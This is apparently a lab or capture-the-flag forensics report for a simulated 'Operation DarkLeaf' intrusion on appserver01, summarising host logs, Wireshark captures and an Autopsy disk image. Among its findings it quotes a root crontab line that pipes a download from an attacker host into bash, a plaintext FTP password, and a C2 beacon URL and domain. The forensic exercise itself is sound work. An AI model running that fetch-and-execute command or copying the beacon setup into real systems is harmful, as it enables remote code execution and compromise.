# BrightLeaf-Incident-Report
Incident investigation report, network &amp; disk forensics evidence for Operation DarkLeaf.
# BrightLeaf Incident Report — Operation DarkLeaf

Incident investigation summary covering host logs (`lecture-file.log`), network traffic (`lecture-file.pcap`), and disk forensics (`lecture-file.img`) for `appserver01` / BrightLeaf.

## Key Findings
- **Compromised Account:** `backup_svc` (SSH login from `45.77.201.9` after failed password attempts across multiple accounts)
- **Privilege Escalation & Persistence:** `sudo` session followed by root `crontab` executing `curl -s http://45.77.201.9/gate.php | bash`
- **Network Forensics:**
  - Open ports / `SYN, ACK` observed across `21`, `22`, and `445` (`10.10.0.20` / `10.10.0.50` / `10.10.0.12`)
  - Plaintext FTP credentials observed: `USER backup_svc` / `PASS Spr1ng#Backup2026`
  - Periodic HTTP C2 beaconing (~20s intervals) to `45.77.201.9` (`GET /gate.php?id=BL12 HTTP/1.1`), with Base64 `X-Update` header (`dXBkYXRlLmRhcmtsZWFmLWMyLm5ldA==` -> `update.darkleaf-c2.net`)
- **Disk Forensics (`lecture-file.img`):**
  - SHA-256 verified: `048d855597d5345e58498caa71e8959862c694f38b7392ead7aac342998162de`
  - Deleted staging file `_TAGING.TXT` recovered in Autopsy (`Operation_DarkLeaf`), showing staged files (`customers.csv`, `payroll_2026.xlsx`, `vpn_keys.zip`) and flag `FLAG{br1ghtleaf_pwn3d_by_darkleaf}`

## Uploaded Evidence in This Repository
- `lecture-file log screenshot.png` — Host log inspection (`type lecture-file.log`)
- `Screenshot 2026-12-04 224917.png` — Wireshark `tcp.flags.syn==1 && tcp.flags.ack==1` filter
- `Screenshot 2026-12-04 225215.png` — Wireshark TCP stream view
- `WhatsApp Image 2026-12-04 at 10.56.51 PM.jpeg` — Wireshark `ftp` filter showing `USER backup_svc` and `PASS Spr1ng#Backup2026`
- `WhatsApp Image 2026-12-04 at 10.59.06 PM.jpeg` — Wireshark `http` filter showing periodic `GET /gate.php?id=BL12` beaconing to `45.77.201.9`
- `WhatsApp Image 2026-12-04 at 11.43.22 PM.jpeg` — Autopsy view showing deleted `_TAGING.TXT` under Deleted Files
